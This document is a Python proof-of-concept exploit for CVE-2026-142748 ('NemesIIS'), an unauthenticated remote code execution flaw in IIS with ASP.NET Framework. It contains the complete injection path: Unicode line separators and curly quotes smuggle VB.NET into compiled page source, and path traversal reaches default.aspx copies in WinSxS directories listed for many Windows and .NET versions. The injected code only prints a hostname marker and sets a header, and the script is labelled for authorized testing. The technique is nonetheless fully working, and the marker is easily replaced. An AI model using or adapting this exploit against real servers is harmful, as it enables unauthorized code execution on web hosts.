#!/usr/bin/env python3
"""PoC for CVE-2026-142748 (NemesIIS): unauthenticated RCE in IIS + ASP.NET Framework.

Sends one crafted GET request to a stock IIS site. VB.NET injected into the
source that ASP.NET generates for a page runs when IIS compiles that page, and
writes this marker followed by the web server's machine name:

    NEMESIIS-RCE:<hostname>

and sets a response header, X-NemesIIS: <nonce>. Either one is a hit.

Standard library only, one explicit target, no command execution.
For authorized testing only.
"""

import argparse
import hashlib
import re
import socket
import ssl
import sys
import time
import uuid
from urllib.parse import urlsplit

LS = "%E2%80%A8"  # U+2028 line separator: ends the #ExternalSource line
LQ = "%E2%80%9C"  # U+201C / U+201D open and close VB.NET string literals and are
RQ = "%E2%80%9D"  # legal in Windows file names, unlike the ASCII double quote

# The marker is written in two halves, so a server that only echoes the request
# URL in an error page can never produce it.
_WRITE_MARK = (
    "Write(" + LQ + "NEMESIIS-R" + RQ + ")",
    "Write(" + LQ + "CE:" + RQ + ")",
)
_WRITE_HOST = ("Write(System.Environment.MachineName)",)

# A second channel: the nonce in a response header, for sites and proxies that
# rewrite the body. The nonce is chosen by this script and appears in the URL, so
# the header is matched by name and by exact value.
_HEADER = "X-NemesIIS"

# VB.NET lines, U+2028-separated, that replace the #ExternalSource file name.
_UNIVERSAL_BODY = (
    ":" + RQ + ",1)",  # closes #ExternalSource("...",1)
    "%23If%20P=0",
    "End%20Sub",
    "Shared%20Sub%20New",
    "Dim%20r=HttpContext.Current.Response",
) + tuple("r." + line for line in _WRITE_MARK + _WRITE_HOST) + (
    "r.Headers(" + LQ + _HEADER + RQ + ")=" + LQ + "{nonce}" + RQ,
    "r.Flush",  # both markers reach the client before the request is ended
    "r.End",
    "End%20Sub",
    "Sub%20R(__ctrl)",
    "%23Const%20P=1",
    "%23EndIf",
)

# WinSxS copies of the ASP.NET Web Administration Tool default.aspx: a
# DCS-compressed file without a language directive, so ASP.NET compiles it as
# VB.NET. The directory name depends on the .NET Framework build and the
# Windows version; a 64-bit system also carries the x86 component.
WINSXS_DIRS = (
    # Windows Server 2019 and 2016, in-box .NET Framework (tested on VMs installed
    # from Microsoft's evaluation media)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15713.0_none_ed855a5f1b45acc8",  # 2019, 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14305.0_none_fcbb17e70d035e22",  # 2016, 4.6.2
    # Windows Server 2022, in-box .NET Framework 4.8 (lab tested)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15806.0_none_ef6ed2fb18694515",
    # Windows Server 2025, in-box 4.8.1 (tested on a VM installed from Microsoft's evaluation
    # media; Windows 11 LTSC 2024 carries the same component)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15912.0_none_f151494915932ca3",
    # Windows 11, in-box 4.8.1 (name from the Searchlight write-up; not tested here)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b",
    # Offline installers on Windows 10 / Server 2016 and later (not tested here)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15840.3_none_ef68d661186ea5c4",  # 4.8.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15744.161_none_e43af07bbe6f8f08",  # 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15552.17062_none_5c076eac410995cb",  # 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14928.17072_none_54c0ce049c17eb90",  # 4.7.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.14320.17035_none_b49003d23d027f4f",  # 4.7
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.10608.17020_none_6659cc18553657c6",  # 4.6.2
    # Offline installers on Windows 8.1 / Server 2012 R2 (not tested here)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9696.16561_none_22a60268a7161780",  # 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9680.16462_none_2197a952a8096c9d",  # 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9664.16426_none_1d363a66af05244f",  # 4.7.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9648.17035_none_18da414ab5fbd672",  # 4.7
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9632.17020_none_17cb7076b6ef78c3",  # 4.6.2
    # Offline installers on Windows 8 / Server 2012 (not tested here)
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9296.16561_none_01eacd562be8b2fc",  # 4.8
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9280.16462_none_00dc74402cdc0819",  # 4.7.2
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9264.16426_none_fc7b055433d7bfcb",  # 4.7.1
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9248.17035_none_f81f0c383ace71ee",  # 4.7
    "x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.9232.17020_none_f7103b643bc2143f",  # 4.6.2
)


def path_universal(winsxs_dir, nonce, body=_UNIVERSAL_BODY):
    """A cookieless token, a smuggled colon, then '...' traversal to a WinSxS
    VB.NET page. The injected Shared Sub New runs before ASP.NET raises its
    "leading .." error. The nonce is the value of the injected header and only
    changes the URL, so each run compiles a fresh page: the constructor runs once
    per compiled page."""
    lines = tuple(line.replace("{nonce}", nonce) for line in body)
    return (
        "/(X(A))/" + LS.join(lines + ("'",))
        + "/..." * 8 + "/Windows/WinSxS/" + winsxs_dir
        + "/default.aspx/" + "s" * 42 + "/..?" + "\\.." * 14 + "?x"
    )


def build_request(target, path):
    parts = urlsplit(target)
    if parts.scheme not in ("http", "https") or not parts.hostname:
        raise SystemExit("target must be an http(s) URL")
    tls = parts.scheme == "https"
    request = (
        "GET " + path + " HTTP/1.1\r\n"
        "Host: " + parts.netloc + "\r\n"
        "User-Agent: nemesiis-cve-2026-142748-poc\r\n"
        "Accept: */*\r\n"
        "Connection: close\r\n"
        "\r\n"
    ).encode("ascii")
    return parts.hostname, parts.port or (443 if tls else 80), tls, request


def send(host, port, tls, request, timeout, insecure):
    sock = socket.create_connection((host, port), timeout=timeout)
    try:
        if tls:
            context = ssl.create_default_context()
            if insecure:
                context.check_hostname = False
                context.verify_mode = ssl.CERT_NONE
            sock = context.wrap_socket(sock, server_hostname=host)
        sock.settimeout(timeout)
        sock.sendall(request)
        chunks = []
        while True:
            try:
                chunk = sock.recv(65536)
            except socket.timeout:
                break
            if not chunk:
                break
            chunks.append(chunk)
        return b"".join(chunks)
    finally:
        sock.close()


def dechunk(body):
    out, rest = b"", body
    while rest:
        line, _, rest = rest.partition(b"\r\n")
        try:
            size = int(line.split(b";", 1)[0], 16)
        except ValueError:
            return body
        if size == 0:
            return out
        out += rest[:size]
        rest = rest[size + 2:]
    return out


def attempt(host, port, tls, request, timeout, insecure, verbose, nonce=None):
    """Returns True when a marker came back, otherwise the HTTP status code."""
    response = send(host, port, tls, request, timeout, insecure)
    head, _, body = response.partition(b"\r\n\r\n")
    status = head.split(b"\r\n", 1)[0].decode("latin-1") if head else "NO RESPONSE"
    if b"transfer-encoding: chunked" in head.lower():
        body = dechunk(body)
    if verbose:
        print(head.decode("latin-1"))
        print("body[" + str(len(body)) + "]: " + repr(body[:600]))
    print("status=" + status)
    found = re.search(rb"NEMESIIS-RCE:([^\s<>&\"']{1,63})", body)
    if found:
        print("result=VULNERABLE marker=NEMESIIS-RCE:" + found.group(1).decode("latin-1"))
        return True
    if nonce and re.search(rb"(?im)^x-nemesiis:[ \t]*" + nonce.encode("ascii") + rb"[ \t]*\r?$", head):
        print("result=VULNERABLE header=X-NemesIIS:" + nonce)
        return True
    parts = status.split(" ")
    return parts[1] if len(parts) > 1 and parts[1].isdigit() else None


def main():
    parser = argparse.ArgumentParser(
        description="CVE-2026-142748 (NemesIIS) PoC: one GET request; prints "
                    "NEMESIIS-RCE:<hostname> when the injected VB.NET runs. "
                    "Authorized testing only.")
    parser.add_argument("--target", required=True,
                        help="base URL of one IIS site, e.g. https://iis.example.com")
    parser.add_argument("--winsxs", action="append",
                        help="WinSxS directory name that holds default.aspx; repeatable, "
                             "replaces the built-in names")
    parser.add_argument("--nonce",
                        help="8 lowercase hex digits: the value of the injected X-NemesIIS header "
                             "and part of the request path (default: random, so each run compiles "
                             "a fresh page)")
    parser.add_argument("--timeout", type=float, default=15.0, help="socket timeout in seconds")
    parser.add_argument("--insecure", action="store_true", help="skip TLS certificate verification")
    parser.add_argument("--dry-run", action="store_true", help="print the requests instead of sending")
    parser.add_argument("--verbose", action="store_true",
                        help="print response headers and a body preview")
    args = parser.parse_args()

    if args.nonce is not None and not re.fullmatch(r"[0-9a-f]{8}", args.nonce):
        parser.error("--nonce must be 8 lowercase hex digits")
    nonce = args.nonce or uuid.uuid4().hex[:8]
    vulnerable = False
    rejects = 0
    for name in (args.winsxs or WINSXS_DIRS):
        path = path_universal(name, nonce)
        host, port, tls, request = build_request(args.target, path)
        if args.dry_run:
            print("GET " + path)
            print("request_sha256=" + hashlib.sha256(request).hexdigest())
            continue
        print("target=" + args.target + " winsxs=" + name)
        started = time.monotonic()
        try:
            outcome = attempt(host, port, tls, request, args.timeout, args.insecure, args.verbose, nonce)
        except OSError as error:
            print("error=" + str(error))
            continue
        if outcome is True:
            vulnerable = True
            break
        print("result=not confirmed")
        if outcome == "500" and time.monotonic() - started >= 0.25:
            # A compilation takes a fraction of a second; a module that fails first does not.
            print("note: 500 after %.1f s, long enough for a compilation. The page compiled, but the injected"
                  " VB.NET did not run: the application may compile pages as C# (defaultLanguage)."
                  % (time.monotonic() - started))
        rejects = rejects + 1 if outcome == "400" else 0
        if rejects >= 2:
            # The patched build rejects the request itself, whatever the directory name.
            # Two in a row, because a lone 400 did not repeat on every live host.
            print("stopped: 400 on two names in a row, the remaining names would be rejected the same way")
            break
    sys.exit(1 if vulnerable else 0)


if __name__ == "__main__":
    main()
